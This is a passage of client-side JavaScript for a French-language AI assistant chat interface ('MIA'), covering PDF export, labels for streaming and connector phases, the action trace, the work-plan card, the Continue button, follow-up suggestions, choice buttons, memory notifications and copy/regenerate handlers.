                const richRes = await fetchWithSessionGuard(`/chat/message/${encodeURIComponent(messageId)}/html`, {
                    headers: {
                        'X-CSRF-Token': csrfToken,
                        'Accept': 'application/json',
                    },
                });
                if (richRes.ok) {
                    const richData = await richRes.json().catch(() => ({}));
                    if (typeof richData?.html === 'string' && richData.html.trim()) {
                        htmlForPdf = richData.html;
                    }
                }
            } catch (err) {
                if (err instanceof Error && err.message === 'SESSION_EXPIRED') throw err;
            }
        }

        const res = await fetchWithSessionGuard(`/chat/message/${encodeURIComponent(messageId)}/pdf`, {
            method: 'POST',
            headers: {
                'X-CSRF-Token': csrfToken,
                'Content-Type': 'application/json',
                'Accept': 'application/pdf',
            },
            body: JSON.stringify({ html: htmlForPdf }),
        });

        if (!res.ok) {
            const data = await res.json().catch(() => ({}));
            throw new Error(data.error || `HTTP ${res.status}`);
        }

        const blob = await res.blob();
        const filename = parseFilenameFromContentDisposition(res.headers.get('Content-Disposition'))
            || `message-${messageId}.pdf`;
        downloadBlobAsFile(blob, filename);
    } catch (err) {
        if (err instanceof Error && err.message === 'SESSION_EXPIRED') return;
        showToast(t('Export PDF impossible.'), 'error');
    } finally {
        exportBtn.disabled = false;
        exportBtn.innerHTML = originalHtml;
    }
}

const STREAM_PHASE_LABELS = {
    analyzing:                 t('Analyse de votre demande…'),
    searching_knowledge_base:  t('Recherche dans mes documents de référence…'),
    searching_knowledge_bases: t('Recherche dans les bases de connaissances…'),
    mybrain_dig:               t('Nouvelle recherche dans le cerveau MyBrain…'),
    mybrain_read:              t('Lecture d’une fiche MyBrain…'),
    mybrain_feed:              t('Préparation de l’apport au cerveau MyBrain…'),
    schedule_prepare:          t('Préparation de la tâche programmée…'),
    assistant_prepare:         t('Préparation de l’assistant…'),
    workflow_prepare:          t('Préparation du workflow…'),
    generating_avatar:         t('Création de l’avatar de l’assistant…'),
    web_search:                t('Recherche complémentaire sur Internet…'),
    generating:                t('En réflexion…'),
    generating_image:          t('Génération de l\'image…'),
    drive_search:              t('Recherche dans votre Google Drive…'),
    drive_read:                t('Lecture du document Google Drive…'),
    drive_list:                t('Contenu du dossier Google Drive…'),
    drive_recent:              t('Fichiers récents de votre Google Drive…'),
    gmail_search:              t('Recherche dans vos emails Gmail…'),
    gmail_read:                t('Lecture de l\'email…'),
    gmail_attachment:          t('Lecture de la pièce jointe…'),
    outlook_search:            t('Recherche dans vos emails Outlook…'),
    outlook_read:              t('Lecture de l\'email Outlook…'),
    outlook_attachment:        t('Lecture de la pièce jointe Outlook…'),
    calendar_search:           t('Consultation de votre agenda…'),
    calendar_read:             t('Lecture de l\'évènement…'),
    calendar_slots:            t('Recherche de créneaux libres…'),
    mscalendar_search:         t('Consultation de votre agenda Outlook…'),
    mscalendar_read:           t('Lecture de l\'évènement Outlook…'),
    mscalendar_slots:          t('Recherche de créneaux libres dans Outlook…'),
    mscalendar_rooms:          t('Recherche de salles de réunion…'),
    web_read:                  t('Lecture de la page web…'),
    conversation_search:       t('Recherche dans vos anciennes conversations…'),
    // Fenêtre de contexte : longue conversation résumée, fichier ancien relu,
    // résultat d'outil démesuré condensé (ContextWindow, ResultCondenser).
    summarizing:               t('Résumé du début de la conversation…'),
    conversation_file:         t('Relecture d’un fichier de la conversation…'),
    condensing:                t('Synthèse d’un résultat volumineux…'),
    emails_search:             t('Recherche dans vos emails Gmail et Outlook…'),
    agendas_search:            t('Consultation de vos agendas Google et Outlook…'),
    everywhere_search:         t('Recherche dans toutes vos sources…'),
    // Tables de travail (WorkTableTools) : collecte exhaustive d'une source,
    // puis croisements, filtres et comptages faits par le serveur.
    table_collect:             t('Collecte des éléments dans une liste…'),
    table_work:                t('Travail sur les tables de travail…'),
    table_enrich:              t('Enrichissement de la table…'),
    table_act:                 t('Préparation des actions sur la table…'),
    tasks_read:                t('Consultation de vos tâches Google…'),
    mstodo_read:               t('Consultation de vos tâches Microsoft To Do…'),
    slack_search:              t('Recherche dans vos conversations Slack…'),
    slack_read:                t('Lecture de la conversation Slack…'),
    teams_search:              t('Recherche dans vos conversations Teams…'),
    teams_read:                t('Lecture de la conversation Teams…'),
    sharepoint_search:         t('Recherche dans SharePoint…'),
    sharepoint_read:           t('Lecture dans SharePoint…'),
    n8n_list:                t('Recherche de l\u2019automatisation n8n…'),
    n8n_run:                   t('Exécution de l\u2019automatisation n8n…'),
    mcp_call:                  t('Appel au connecteur…'),
    gamma_generate:            t('Préparation de la présentation Gamma…'),
    drive_write:               t('Écriture dans votre Google Drive…'),
    // Rangement : phase distincte de drive_write — à ce stade MIA ne fait que
    // résoudre le fichier et le dossier pour la carte d'approbation, rien
    // n'est encore écrit.
    drive_organize:            t('Préparation d’un rangement Google Drive…'),
    drive_format:              t('Préparation de la mise en forme du document…'),
    drive_copy:                t('Préparation de la copie du fichier…'),
    sheets_format:             t('Préparation de la mise en forme de la feuille…'),
    memorizing:                t('Mise à jour de votre mémoire…'),
};

/**
 * Pile des actions effectuées par MIA avant de répondre (recherches KB /
 * Internet, lectures de connecteurs, écritures en attente…). Rendue en tête de
 * .msg-body — HORS .msg-content : re-rendu à chaque delta markdown, jamais
 * dans data-raw donc jamais dans Copier ni les exports PDF/Word.
 * Entrées {t, l, d?, ok} fabriquées par le serveur (libellé `l` inclus —
 * source unique ChatController::ACTION_LABELS, aucune table côté client).
 * Au-delà de ACTION_TRACE_VISIBLE lignes, le reste se replie sous un bouton
 * « +N autres actions » (délégation de clic plus bas).
 * NOTE SYNCHRONISATION : templates/partials/message.php rend la même
 * structure côté serveur (chargement de page) — toute évolution ici doit y
 * être répercutée.
 */
const ACTION_TRACE_VISIBLE = 5;

function renderActionTrace(bodyEl, actions, running = []) {
    if (!bodyEl || !Array.isArray(actions)) return;
    running = Array.isArray(running) ? running : [];
    let trace = bodyEl.querySelector(':scope > .msg-trace');
    if (actions.length === 0 && running.length === 0) {
        trace?.remove();
        return;
    }
    if (!trace) {
        trace = document.createElement('div');
        trace.className = 'msg-trace';
        // Sous la carte du plan quand elle existe (plan, puis ce qui a été fait).
        const plan = bodyEl.querySelector(':scope > .msg-plan');
        bodyEl.insertBefore(trace, plan ? plan.nextSibling : bodyEl.firstChild);
    }
    const expanded = trace.classList.contains('expanded');
    const rows = actions.map((a, i) => {
        const failed = a && a.ok === false;
        const hidden = !expanded && i >= ACTION_TRACE_VISIBLE ? ' hidden' : '';
        const detail = a && a.d ? `<span class="msg-trace-detail">${escHtml(String(a.d))}</span>` : '';
        // `i` = famille visuelle (mail, agenda, tâche, fichier…) résolue par le
        // serveur (ChatController::ACTION_ICONS) et posée aussi bien sur le flux
        // live que sur l'historique relu en base ; le glyphe vient de main.css.
        // Repli 'check' = comportement d'origine pour une entrée sans famille.
        const icon = failed ? 'warn' : String((a && a.i) || 'check');
        return `<div class="msg-trace-row${failed ? ' is-failed' : ''}"${hidden}>`
            + `<span class="msg-trace-icon" data-icon="${escHtml(icon)}" aria-hidden="true"></span>`
            + `<span class="msg-trace-label">${escHtml(String((a && a.l) || ''))}</span>${detail}</div>`;
    });
    const more = !expanded && actions.length > ACTION_TRACE_VISIBLE
        ? `<button type="button" class="msg-trace-more">+${actions.length - ACTION_TRACE_VISIBLE} autre${actions.length - ACTION_TRACE_VISIBLE > 1 ? 's' : ''} action${actions.length - ACTION_TRACE_VISIBLE > 1 ? 's' : ''}</button>`
        : '';
    // Appels EN COURS : toujours visibles (hors repli), en bas de la pile.
    const live = running.map(a => {
        const detail = a && a.d ? `<span class="msg-trace-detail">${escHtml(String(a.d))}</span>` : '';
        return `<div class="msg-trace-row is-running">`
            + `<span class="msg-trace-icon" data-icon="running" aria-hidden="true"></span>`
            + `<span class="msg-trace-label">${escHtml(String((a && a.l) || ''))}</span>${detail}</div>`;
    });
    trace.innerHTML = rows.join('') + more + live.join('');
}

/**
 * Carte « Plan de travail » (outil plan_de_travail) : en tête de la réponse,
 * remplacée à chaque mise à jour. NOTE SYNCHRONISATION : même structure que
 * templates/partials/message.php (rendu au chargement de la page).
 * plan = {etapes: [{titre, statut}], commentaire?}
 */
const PLAN_STATUS_LABELS = {
    a_faire: () => t('À faire'),
    en_cours: (live) => (live ? t('En cours') : t('Non terminée')),
    attente: () => t('À valider'),
    fait: () => t('Fait'),
    abandonne: () => t('Abandonnée'),
};
/**
 * Carte du plan de travail. `live` : la réponse s'écrit encore — seule une
 * carte vivante anime ses étapes « en cours ». Une réponse finie n'a plus rien
 * qui tourne : une étape restée « en cours » n'a pas été terminée, une étape
 * « en attente » attend la décision sur une carte (PlanTools::WAITING).
 * NOTE SYNCHRONISATION : templates/partials/message.php (rendu d'une réponse finie).
 */
function renderPlanCard(bodyEl, plan, live = false) {
    if (!bodyEl || !plan || !Array.isArray(plan.etapes) || plan.etapes.length === 0) return;
    let card = bodyEl.querySelector(':scope > .msg-plan');
    if (!card) {
        card = document.createElement('div');
        card.className = 'msg-plan';
        bodyEl.insertBefore(card, bodyEl.firstChild);
    }
    card.classList.toggle('is-live', !!live);
    const done = plan.etapes.filter(s => s && s.statut === 'fait').length;
    const steps = plan.etapes.map(s => {
        const statut = PLAN_STATUS_LABELS[s && s.statut] ? s.statut : 'a_faire';
        return `<li class="msg-plan-step" data-status="${escHtml(statut)}">`
            + `<span class="msg-plan-mark" aria-hidden="true"></span>`
            + `<span class="msg-plan-title">${escHtml(String((s && s.titre) || ''))}</span>`
            + `<span class="msg-plan-status">${escHtml(PLAN_STATUS_LABELS[statut](!!live))}</span></li>`;
    }).join('');
    const note = plan.commentaire ? `<div class="msg-plan-note">${escHtml(String(plan.commentaire))}</div>` : '';
    // « Refaire en workflow » : même rendu que templates/partials/message.php.
    // L'adresse est lue au clic (la réponse n'a son identifiant qu'une fois enregistrée).
    const toWorkflow = window.WORKFLOWS_USABLE && plan.etapes.length >= 2
        ? `<a class="msg-plan-workflow" href="/workflows/new" title="${escAttr(t('Faire de ce plan un workflow réutilisable'))}">`
            + `<svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">${window.WORKFLOW_ICON || ''}</svg>`
            + `${escHtml(t('Refaire en workflow'))}</a>`
        : '';
    card.innerHTML = `<div class="msg-plan-head"><span class="msg-plan-icon" aria-hidden="true"></span>`
        + `<span>${escHtml(t('Plan de travail'))}</span>`
        + `<span class="msg-plan-count">${done}/${plan.etapes.length}</span>${toWorkflow}</div>`
        + `<ol class="msg-plan-steps">${steps}</ol>${note}`;
}

/** Note d'avancement du modèle (vide = retirée). Sous la pile d'actions. */
function renderProgressNote(bodyEl, note) {
    if (!bodyEl) return;
    let el = bodyEl.querySelector(':scope > .msg-progress');
    if (!note) { el?.remove(); return; }
    if (!el) {
        el = document.createElement('div');
        el.className = 'msg-progress';
        const trace = bodyEl.querySelector(':scope > .msg-trace');
        const plan = bodyEl.querySelector(':scope > .msg-plan');
        const after = trace || plan;
        bodyEl.insertBefore(el, after ? after.nextSibling : bodyEl.firstChild);
    }
    el.textContent = String(note);
}

/**
 * Bouton « Continuer » : sous la DERNIÈRE réponse quand elle peut être
 * poursuivie (plan inachevé, budget d'allers-retours atteint — data-suite
 * posé par le serveur) et qu'aucune carte n'y attend plus de décision. Un
 * clic envoie « Continue. » comme un message ordinaire : le serveur rappelle
 * au modèle le plan resté inachevé et l'issue des cartes.
 */
function syncContinueButton() {
    const wrap = document.getElementById('chatMessages');
    if (!wrap) return;
    // Mêmes moments (fin d'une réponse, décision sur une carte, changement de
    // conversation, chargement) : les choix proposés suivent.
    syncChoicePrompts();
    wrap.querySelectorAll('.msg-continue').forEach(el => el.remove());
    // La suggestion de suite aussi — même quand aucun bouton « Continuer »
    // n'est posé (le retour anticipé plus bas), d'où l'appel différé.
    queueMicrotask(syncComposerSuggestion);
    const messages = wrap.querySelectorAll(':scope > .message');
    const last = messages[messages.length - 1];
    // La dernière réponse du modèle, suivie au plus de messages d'issue (✅…)
    // et de cartes seules : ceux-là ne portent pas de data-suite.
    let target = null;
    for (let i = messages.length - 1; i >= 0; i--) {
        const m = messages[i];
        if (m.classList.contains('message-user')) break;
        if (m.dataset.suite) { target = m; break; }
    }
    const live = activeStreams.get(String(convId() || ''));
    if (!target || !last || (live && !live.done)) return;
    if (pendingBatchCards().length > 0 || document.querySelector('#chatMessages .mail-draft-card:not(.is-done):not(.is-cancelled):not(.is-failed) .drive-confirm-actions')) return;
    // Même coque qu'une réponse (avatar réservé) : alignée sur le fil.
    const row = document.createElement('div');
    row.className = 'message message-assistant msg-continue';
    row.innerHTML = '<div class="msg-avatar assistant-avatar drive-batch-spacer" aria-hidden="true"></div><div class="msg-body"></div>';
    const btn = document.createElement('button');
    btn.type = 'button';
    btn.className = 'btn-secondary msg-continue-btn';
    btn.textContent = target.dataset.suite === 'budget' ? t('Continuer (étapes restantes)') : t('Continuer');
    btn.addEventListener('click', () => {
        row.remove();
        msgInput.value = t('Continue.');
        submitForm();
    });
    row.querySelector('.msg-body').appendChild(btn);
    last.insertAdjacentElement('afterend', row);
}

/**
 * Suggestion de suite (FollowUpSuggestion) : la prochaine demande probable,
 * proposée en grisé dans la zone de saisie sous la DERNIÈRE réponse du modèle,
 * reprise d'un appui sur Tab (composer-hints.js affiche et reprend).
 *
 * Rien n'est proposé tant que la réponse s'écrit, qu'une génération tourne
 * dans la conversation, qu'une carte attend une décision, que des choix en
 * boutons sont ouverts ou que le bouton « Continuer » est posé (ce sont déjà
 * des suites), ni sous une erreur. Une suggestion déjà calculée est relue sur
 * le message (data-suggestion, '' = aucune suite) ; sinon elle est demandée
 * UNE fois par page — le serveur la garde avec la réponse, refuse les
 * réponses anciennes et ne facture qu'un appel par réponse.
 */
const composerSuggestionAsked = new Set();

function composerSuggestionTarget() {
    const wrap = document.getElementById('chatMessages');
    const cid = String(convId() || '');
    if (!wrap || !cid) return null;
    const messages = wrap.querySelectorAll(':scope > .message');
    const last = messages[messages.length - 1];
    // Une carte en fin de fil ou le bouton « Continuer » sont des .message
    // sans identifiant : la suite est déjà là.
    if (!last || !last.classList.contains('message-assistant') || !last.dataset.messageId) return null;
    if (last.classList.contains('msg-continue') || last.dataset.suite) return null;
    if (last.querySelector('.msg-content.streaming, .msg-error, .choice-card[data-state="live"]')) return null;
    const live = activeStreams.get(cid);
    if (live && !live.done) return null;
    const inline = inlineControllers.get(cid);
    if (inline && !inline.done) return null;
    for (const job of activeJobs.values()) {
        if (!job.done && String(job.convId) === cid) return null;
    }
    if (pendingBatchCards().length > 0 || wrap.querySelector('.mail-draft-card:not(.is-done):not(.is-cancelled):not(.is-failed) .drive-confirm-actions')) return null;
    return last;
}

function syncComposerSuggestion() {
    const hints = window.MiaComposerHints;
    if (!hints || typeof hints.setSuggestion !== 'function') return;
    const target = window.COMPOSER_SUGGEST && !document.body.classList.contains('voice-chat-on')
        ? composerSuggestionTarget() : null;
    if (!target) { hints.setSuggestion(null); return; }
    if (typeof target.dataset.suggestion === 'string') { hints.setSuggestion(target.dataset.suggestion); return; }

    hints.setSuggestion(null);
    const msgId = String(target.dataset.messageId);
    const cid = String(convId() || '');
    if (composerSuggestionAsked.has(msgId)) return;
    composerSuggestionAsked.add(msgId);
    const fd = new FormData();
    fd.append('message_id', msgId);
    // Appel de fond : une session expirée ou une panne ne disent rien (la
    // suggestion manque, c'est tout).
    fetch(`/chat/${cid}/suggest`, { method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd })
        .then(r => (r.ok ? r.json() : null))
        .then(data => {
            if (!data) return;
            // Une suggestion préparée a coûté quelques crédits : le total de
            // la conversation et le solde le disent tout de suite.
            if (String(convId() || '') === cid && data.conversation_credits_total !== undefined) {
                applyConversationCreditsTotal(data.conversation_credits_total);
                applyQuotaStatus(data.quota_status || null);
            }
            if (typeof data.suggestion !== 'string') return;
            target.dataset.suggestion = data.suggestion;
            if (String(convId() || '') === cid) syncComposerSuggestion();
        })
        .catch(() => {});
}
window.syncComposerSuggestion = syncComposerSuggestion;

/**
 * Choix proposés en boutons (choice-buttons.js) : état de chaque carte du fil.
 *
 * Une carte n'est ACTIVE que si personne n'y a encore répondu — aucun message
 * de l'utilisateur après elle —, que sa réponse est finie (bloc refermé, plus
 * rien ne s'écrit dans la conversation) et qu'aucune réponse plus récente ne
 * porte d'autres choix. Sinon elle reste lisible, inerte, l'option envoyée
 * cochée. Appelée après chaque message ajouté (appendMessage) et aux mêmes
 * moments que le bouton « Continuer » ; sans carte dans le fil, elle ne coûte
 * qu'une requête DOM.
 */
function syncChoicePrompts() {
    const wrap = document.getElementById('chatMessages');
    if (!wrap || !window.MiaChoices) return;
    const cards = wrap.querySelectorAll('.choice-card');
    if (!cards.length) return;

    const messages = Array.from(wrap.querySelectorAll(':scope > .message'));
    const live = activeStreams.get(String(convId() || ''));
    const writing = !!(live && !live.done);
    const lastMessageWithChoices = cards[cards.length - 1].closest('.message');

    cards.forEach(card => {
        // Une carte DANS l'aperçu d'un fichier livré n'est pas une question posée.
        if (card.closest('.file-card')) return;
        const msg = card.closest('.message');
        const content = card.closest('.msg-content');
        let answer = null;
        for (let i = messages.indexOf(msg) + 1; i > 0 && i < messages.length; i++) {
            if (messages[i].classList.contains('message-user')) { answer = messages[i]; break; }
        }

        let state;
        if (answer) state = 'answered';
        else if (content && content.classList.contains('streaming')) state = 'pending';
        else if (card.dataset.closed !== '1') state = 'incomplete';
        else if (msg !== lastMessageWithChoices) state = 'superseded';
        else if (writing) state = 'pending';
        else state = card.dataset.state === 'sending' ? 'sending' : 'live';

        const answerText = answer ? (answer.querySelector('.msg-content')?.textContent || '') : '';
        window.MiaChoices.applyState(card, state, answerText);
        // Question « Version rapide / soignée » posée avant l'écriture : les
        // cases du modèle et du logo de l'entreprise se posent dessous.
        if (msg && msg.dataset.polishOffer) window.MiaFiles?.offerRefs?.(card, msg.dataset.polishOffer, state);
    });
}

/**
 * Un choix touché : son libellé (ou, choix multiple, les libellés retenus, un
 * par ligne) part comme un message ordinaire — le serveur ne fait aucune
 * différence avec un message tapé. Le brouillon du composer est conservé.
 */
async function sendChoiceAnswer(card, chosen) {
    const values = chosen.map(o => String(o.dataset.value || '').trim()).filter(Boolean);
    if (!values.length || card.dataset.state !== 'live') return;

    const draft = msgInput.value;
    chosen.forEach(o => o.classList.add('is-chosen'));
    window.MiaChoices.applyState(card, 'sending');
    try {
        await submitForm({ text: values.join('\n') });
    } finally {
        // Les outils de génération vident le champ en partant : le brouillon
        // tapé avant le clic n'avait rien à voir avec le choix.
        if (draft.trim() !== '' && msgInput.value === '') {
            msgInput.value = draft;
            msgInput.dispatchEvent(new Event('input', { bubbles: true }));
        }
        // Refusé avant l'envoi (session expirée, création impossible) : rien
        // n'est parti, la carte redevient active. Sinon le message de
        // l'utilisateur, déjà dans le fil, la clôt.
        delete card.dataset.state;
        syncChoicePrompts();
    }
}

chatMsgs?.addEventListener('click', (e) => {
    const card = e.target.closest('.choice-card');
    if (!card || !window.MiaChoices || card.dataset.state !== 'live') return;

    const option = e.target.closest('.choice-option');
    if (option) {
        e.preventDefault();
        if (card.dataset.multiple === '1') window.MiaChoices.toggle(card, option);
        else sendChoiceAnswer(card, [option]);
        return;
    }
    if (e.target.closest('.choice-submit')) {
        e.preventDefault();
        sendChoiceAnswer(card, window.MiaChoices.selected(card));
        return;
    }
    if (e.target.closest('.choice-other')) {
        e.preventDefault();
        msgInput.focus();
    }
});

chatMsgs?.addEventListener('keydown', (e) => {
    const card = e.target.closest?.('.choice-card');
    if (card && window.MiaChoices?.handleKey(card, e)) e.preventDefault();
});

/**
 * Pastille « Mémoire » : confirme visuellement ce qui vient de changer dans la
 * mémoire de l'utilisateur — ajouté, corrigé, retiré (avec « Annuler »), ou en
 * attente de sa confirmation. Posée sous la bulle (hors .msg-content, re-rendu
 * à chaque delta markdown, qui l'écraserait). Éphémère : la confirmation
 * durable est dans le texte de la réponse, persisté en base.
 * payload = {faits, modifies, oublies: [{content, theme}], proposes, doublons, plein}
 * `titre`/`lien`/`lien_texte` : la même pastille sert les règles des tâches.
 */
function renderMemoryChip(bodyEl, payload) {
    if (!bodyEl || !payload) return;
    const strings = (v) => (Array.isArray(v) ? v.map(x => String(x)) : []);
    const faits = strings(payload.faits);
    const modifies = strings(payload.modifies);
    const proposes = strings(payload.proposes);
    const oublies = Array.isArray(payload.oublies) ? payload.oublies.filter(o => o && o.content) : [];
    if (!faits.length && !modifies.length && !proposes.length && !oublies.length && !payload.plein) return;

    const chip = document.createElement('div');
    chip.className = 'memory-chip';
    const icon = '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" '
        + 'stroke-width="2" stroke-linecap="round" stroke-linejoin="round">'
        + '<path d="M19 21l-7-5-7 5V5a2 2 0 0 1 2-2h10a2 2 0 0 1 2 2z"/></svg>';

    function group(titleText, items, withIcon) {
        const title = document.createElement('div');
        title.className = 'memory-chip-title';
        title.innerHTML = (withIcon ? icon : '') + '<span></span>';
        title.querySelector('span').textContent = titleText;
        chip.appendChild(title);
        if (!items.length) return null;
        const list = document.createElement('ul');
        list.className = 'memory-chip-list';
        items.forEach(text => {
            const li = document.createElement('li');
            li.textContent = text;
            list.appendChild(li);
        });
        chip.appendChild(list);
        return list;
    }

    let first = true;
    const next = () => { const f = first; first = false; return f; };
    if (faits.length || (payload.plein && !modifies.length && !oublies.length && !proposes.length)) {
        const titre = String(payload.titre || t('Ajouté à votre mémoire'));
        group(payload.plein && !faits.length
            ? (payload.titre ? titre + t(' — liste pleine, rien enregistré') : t('Mémoire pleine — rien enregistré'))
            : titre, faits, next());
    }
    if (modifies.length) group(t('Corrigé dans votre mémoire'), modifies, next());
    if (proposes.length) group(t('À confirmer dans votre mémoire'), proposes, next());
    if (oublies.length) {
        const list = group(t('Retiré de votre mémoire'), oublies.map(o => String(o.content)), next());
        // « Annuler » : le souvenir revient tel quel, comme écrit par la personne.
        if (list) {
            Array.from(list.children).forEach((li, i) => {
                const undo = document.createElement('button');
                undo.type = 'button';
                undo.className = 'memory-chip-undo';
                undo.textContent = t('Annuler');
                undo.addEventListener('click', async () => {
                    undo.disabled = true;
                    const fd = new FormData();
                    fd.append('content', String(oublies[i].content));
                    fd.append('theme', String(oublies[i].theme || 'autre'));
                    try {
                        const res = await fetch('/settings/memory', {
                            method: 'POST',
                            headers: { 'X-CSRF-Token': csrfToken, 'X-Requested-With': 'XMLHttpRequest', 'Accept': 'application/json' },
                            body: fd,
                        });
                        const data = await res.json().catch(() => null);
                        if (res.ok && data && data.ok) {
                            undo.replaceWith(document.createTextNode(' — ' + t('rétabli')));
                            return;
                        }
                    } catch (_) {}
                    undo.disabled = false;
                    showToast(t('Impossible de rétablir ce souvenir.'), 'error');
                });
                li.append(' ', undo);
            });
        }
    }

    const link = document.createElement('a');
    link.className = 'memory-chip-link';
    link.href = payload.lien || '/settings/memory';
    link.textContent = payload.lien_texte || t('Gérer ma mémoire');
    chip.appendChild(link);

    bodyEl.appendChild(chip);
}

function buildStreamPhaseEl(phase) {
    const wrap = document.createElement('div');
    wrap.className = 'stream-phase';
    // Trois points qui se rejoignent au centre : main.css (.stream-converge).
    wrap.innerHTML = '<span class="stream-converge" aria-hidden="true"><span><span></span></span><span><span></span></span><span><span></span></span></span>';
    const label = document.createElement('span');
    label.className = 'stream-phase-label';
    label.textContent = STREAM_PHASE_LABELS[phase] || STREAM_PHASE_LABELS.analyzing;
    wrap.appendChild(label);
    return wrap;
}

function updateStreamPhase(contentEl, phase) {
    if (!contentEl) return;
    const label = contentEl.querySelector('.stream-phase-label');
    const text = STREAM_PHASE_LABELS[phase];
    if (label && text) {
        label.textContent = text;
    } else if (text && contentEl.classList.contains('streaming') && contentEl.dataset.raw) {
        // MIA repart chercher après avoir commencé à écrire (un outil, une
        // lecture) : la ligne de phase revient sous le texte, le fragment suivant la
        // retire. Sans elle, la réponse semblerait s'être arrêtée.
        contentEl.appendChild(buildStreamPhaseEl(phase));
        scrollBottom();
    }
}

function finalizeAssistantMessage(contentEl) {
    window.MiaStream.stop(contentEl);
    contentEl.__streamRenderFinalized = true;
    contentEl.classList.remove('streaming');
    contentEl.querySelector('.stream-phase')?.remove();
    const raw = contentEl.dataset.raw || '';

    // Erreur API : on rend un bloc d'erreur propre (jamais de markdown brut).
    let errPayload = null;
    if (contentEl.dataset.errorPayload) {
        try { errPayload = JSON.parse(contentEl.dataset.errorPayload); } catch (_) {}
    } else if (looksLikeErrorMessage(raw)) {
        errPayload = errorPayloadFromText(raw);
    }
    if (errPayload) {
        const mdErr = contentEl.querySelector('.md-render');
        if (mdErr) mdErr.innerHTML = buildErrorBlockHtml(errPayload);
        contentEl.dataset.errorBlock = '1';
        refreshAssistantActions(contentEl.closest('.message'));
        scrollBottom();
        return;
    }

    const mdEl = contentEl.querySelector('.md-render');
    if (mdEl) {
        // Mise à jour par différence : ce qui est déjà écrit ne clignote pas,
        // une image affichée ne se recharge pas.
        window.MiaStream.swap(mdEl, renderAssistantMarkdown(raw, webOfContent(contentEl)));
        hydrateGeneratedFiles(mdEl);
        initCodeCopyBtns(contentEl);
        renderMermaidBlocks(contentEl);
    }
    // Image-only assistant message → swap "Exporter PDF" pour "Sauvegarder"
    refreshAssistantActions(contentEl.closest('.message'));
    scrollBottom();
}

// Clic hors d'un message utilisateur : referme les boutons Copier révélés.
document.addEventListener('click', e => {
    if (e.target.closest('.message-user')) return;
    document.querySelectorAll('.message-user.show-actions')
        .forEach(m => m.classList.remove('show-actions'));
});

// ---- Copier / Regénérer / Sauvegarder ----
document.getElementById('chatMessages')?.addEventListener('click', async e => {
    // Dépliage de la trace d'actions (« +N autres actions ») : pur DOM, pas
    // de re-rendu — les lignes repliées sont déjà là, juste masquées.
    const traceMoreBtn = e.target.closest('.msg-trace-more');
    if (traceMoreBtn) {
        const trace = traceMoreBtn.closest('.msg-trace');
        if (trace) {
            trace.classList.add('expanded');
            trace.querySelectorAll('.msg-trace-row[hidden]').forEach(r => { r.hidden = false; });
        }
        traceMoreBtn.remove();
        return;
    }

    // « Refaire en workflow » : le plan de CETTE réponse, une fois enregistrée.
    const planToWorkflow = e.target.closest('.msg-plan-workflow');
    if (planToWorkflow) {
        const messageId = planToWorkflow.closest('.message')?.dataset?.messageId;
        e.preventDefault();
        if (messageId) window.location.href = '/workflows/new?from=' + encodeURIComponent(String(messageId));
        return;
    }

    // « Refaire régulièrement » : formulaire de tâche pré-rempli depuis CE
    // message, avec les sources cochées en ce moment dans le menu « + ».
    const scheduleBtn = e.target.closest('.btn-schedule');
    if (scheduleBtn) {
        const messageId = scheduleBtn.closest('.message')?.dataset?.messageId;
        if (!messageId) return; // réponse pas encore enregistrée
        e.preventDefault();
        window.location.href = scheduleUrlForMessage(messageId);
        return;
    }

    const copyBtn = e.target.closest('.btn-copy');
    const regenBtn = e.target.closest('.btn-regen');
    const exportPdfBtn = e.target.closest('.btn-export-pdf');
    const exportDocxBtn = e.target.closest('.btn-export-docx');
    const saveImageBtn = e.target.closest('.btn-save-image');
    const copyUserBtn = e.target.closest('.btn-copy-user');

    // Copie d'un message utilisateur (texte brut, pas de markdown à traiter)
    if (copyUserBtn) {
        const raw = copyUserBtn.closest('.message')?.querySelector('.msg-content')?.dataset?.raw || '';
        try {
            await navigator.clipboard.writeText(raw);
        } catch (_err) {
            showToast(t('Impossible de copier le message.'), 'error');
            return;
        }
        copyUserBtn.innerHTML = `<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="20 6 9 17 4 12"/></svg>Copié`;
        copyUserBtn.classList.add('copied');
        setTimeout(() => {
            copyUserBtn.innerHTML = `<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="9" y="9" width="13" height="13" rx="2"/><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"/></svg>Copier`;
            copyUserBtn.classList.remove('copied');
        }, 2000);
        return;
    }

    // Clic sur le texte d'un message utilisateur : révèle/masque son bouton
    // Copier (une sélection de texte en cours ne déclenche pas la bascule).
    const userContent = e.target.closest('.message-user .msg-content');
    if (userContent) {
        if (String(window.getSelection?.() || '') !== '') return;
        const msg = userContent.closest('.message');
        const wasShown = msg.classList.contains('show-actions');
        document.querySelectorAll('.message-user.show-actions')
            .forEach(m => m.classList.remove('show-actions'));
        if (!wasShown) msg.classList.add('show-actions');
        return;
    }

    if (exportPdfBtn) {
        await exportAssistantMessagePdf(exportPdfBtn);
        return;
    }

    if (exportDocxBtn) {
        await exportAssistantMessageDocx(exportDocxBtn);
        return;
    }

    if (saveImageBtn) {
        await saveAssistantImage(saveImageBtn);
        return;
    }

    if (copyBtn) {
        try {
            const copied = await copyAssistantMessage(copyBtn);
            if (!copied) {
                showToast(t('Impossible de copier le message.'), 'error');
                return;
            }
        } catch (_err) {
            showToast(t('Impossible de copier le message.'), 'error');
            return;
        }
        copyBtn.innerHTML = `<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="20 6 9 17 4 12"/></svg>Copié`;
        copyBtn.classList.add('copied');
        setTimeout(() => {
            copyBtn.innerHTML = `<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="9" y="9" width="13" height="13" rx="2"/><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"/></svg>Copier`;
            copyBtn.classList.remove('copied');
        }, 2000);
    }

    if (regenBtn) {
        const msgDiv  = regenBtn.closest('.message');
        const cid     = convId();
        if (!cid || !msgDiv) return;
        // Une réponse s'écrit déjà dans cette conversation : rien à rejouer.
        if (activeStreams.has(String(cid))) return;

        // Remplace par un placeholder streaming
